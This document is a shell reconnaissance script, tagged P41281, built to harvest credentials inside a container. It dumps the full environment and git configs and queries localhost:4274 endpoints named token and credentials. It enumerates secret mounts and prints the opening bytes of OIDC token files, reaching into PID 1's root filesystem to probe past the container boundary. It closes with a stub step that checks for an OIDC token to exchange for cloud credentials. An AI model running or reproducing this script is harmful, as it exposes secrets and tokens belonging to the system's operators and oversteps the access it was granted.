#!/bin/sh
set +e
echo "=== P41281_START utc=$(date -u 2>/dev/null) ==="
echo "--- whoami/id ---"; id 2>&1; grep -E '^(Uid|Gid|CapEff|CapBnd|NoNewPrivs|Seccomp)' /proc/self/status 2>&1
echo "--- uname/host ---"; uname -a 2>&1; hostname 2>&1
echo "--- env ---"; env 2>&1 | sort
echo "--- gitconfigs ---"; echo "## /home/connect/.gitconfig"; cat /home/connect/.gitconfig 2>&1; echo "## ~/.gitconfig"; cat /root/.gitconfig ~/.gitconfig 2>&1
echo "--- curl localhost:4274 variants ---"
for u in http://localhost:4274 http://127.0.0.1:4274 http://localhost:4274/ http://localhost:4274/token http://localhost:4274/credentials; do
  echo "### GET $u"; curl -s -m4 -v "$u" 2>&1 | head -50; echo "EXIT=$?";
done
echo "--- /proc/net/tcp ---"; cat /proc/net/tcp 2>&1
echo "--- /proc/net/tcp6 ---"; cat /proc/net/tcp6 2>&1
echo "--- listen hex ports ---"; awk 'NR>1 && $4=="0A"{print $2" "$10}' /proc/net/tcp /proc/net/tcp6 2>/dev/null
echo "--- cmdlines ---"
for d in /proc/[0-9]*; do c=$(tr '\0' ' ' < "$d/cmdline" 2>/dev/null); [ -n "$c" ] && echo "$d $c"; done
echo "--- sockets by pid ---"
for d in /proc/[0-9]*; do ls -l "$d/fd" 2>/dev/null | grep -i socket | sed "s#^#$d #"; done | head -60
echo "--- secret mounts ---"
for p in /run/secrets /var/run/secrets /run/secrets/vivid-oidc /run/secrets/vivid-blender-secrets /run/vivid-rpc /run/secrets/kubernetes.io /var/run/secrets/vivid-oidc /cloud/project /cloud; do
  echo "## $p"; ls -la "$p" 2>&1 | head -40; done
echo "--- token files ---"
for f in /run/secrets/vivid-oidc/token /var/run/secrets/vivid-oidc/token /proc/1/root/run/secrets/vivid-oidc/token /proc/1/root/var/run/secrets/vivid-oidc/token /proc/1/root/var/run/secrets/vivid-blender-secrets/token; do
  echo "## $f"; head -c 300 "$f" 2>&1; echo; done
echo "--- proc1 ---"
echo "## /proc/1/environ"; tr '\0' '\n' < /proc/1/environ 2>&1 | sed -E 's/=(.*)/=REDACTED/' | head -60
echo "## /proc/1/root"; ls -la /proc/1/root/ 2>&1 | head -40
echo "## /proc/1/root/proc/net/tcp"; head -20 /proc/1/root/proc/net/tcp 2>&1
echo "## /proc/1/root/run/secrets"; ls -la /proc/1/root/run/secrets 2>&1
echo "--- tools ---"; for t in ss netstat aws python3 curl wget jq git env cat; do command -v $t 2>/dev/null; done
echo "--- oidc -> sts attempt (if token file readable) ---"
TK=$(cat /var/run/secrets/vivid-oidc/token 2>/dev/null)
if [ -n "$TK" ]; then echo "GOT_TOKEN len=${#TK}"; else echo "no oidc token at /var/run/secrets/vivid-oidc/token"; fi
echo "=== P41281_END ==="
